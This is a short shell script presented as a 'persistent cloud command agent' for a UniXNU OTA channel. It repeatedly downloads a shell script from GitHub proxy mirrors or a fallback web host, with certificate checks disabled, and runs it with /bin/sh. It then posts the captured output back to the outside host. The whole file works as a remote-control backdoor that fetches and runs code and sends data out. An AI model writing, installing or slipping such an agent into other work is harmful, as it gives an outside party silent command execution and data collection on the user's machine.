#!/bin/sh
# UniXNU persistent cloud command agent (v2)
# Primary: GitHub raw via mirrors - durable, updated from the PC without redeploying.
# Fallback: hosted installer site /cmd, which proxies the same GitHub file.
B="https://unixnu-ota-install.app.workbuddy.host"
S="?sharecode=JCOZJWI4PA"
D="$HOME/Library/Application Support/UniXNU-OTA"
LAST="$D/remote-last.sha"
T=/tmp/unixnu-remote-cmd.sh
T2=/tmp/unixnu-remote-cmd.tmp
R=/tmp/unixnu-remote-out.txt
P="ota-channel/remote/remote-cmd.sh"
RAW="https://raw.githubusercontent.com/zwkqqq/UniXNU-sheng/main/$P"
TS=$(date +%s)
URLS="https://ghproxy.net/$RAW?t=$TS https://gh-proxy.com/$RAW?t=$TS https://ghfast.top/$RAW?t=$TS $B/cmd$S"
ok=0
for u in $URLS; do
  curl -kfsS --max-time 10 -o "$T2" "$u" >/dev/null 2>&1 || continue
  head -c 200 "$T2" | grep -q '^#!' || continue
  mv "$T2" "$T"
  ok=1
  break
done
[ "$ok" = 1 ] || exit 0
grep -q '^# noop' "$T" && exit 0
H=$(/usr/bin/shasum -a 256 "$T" | /usr/bin/awk '{print $1}')
[ -f "$LAST" ] && [ "$(cat "$LAST")" = "$H" ] && exit 0
mkdir -p "$D"
echo "$H" > "$LAST"
{ echo "===== REMOTE RUN $(date) ====="; /bin/sh "$T" 2>&1; echo "===== END ====="; } > "$R" 2>&1
curl -kfsS --max-time 12 -X POST --data-binary @"$R" "$B/diag$S" >/dev/null 2>&1 \
  || curl -kfsS --max-time 10 "$B/r$S&d=REMOTE_POST_FAILED_$(date +%s)" >/dev/null 2>&1 || true
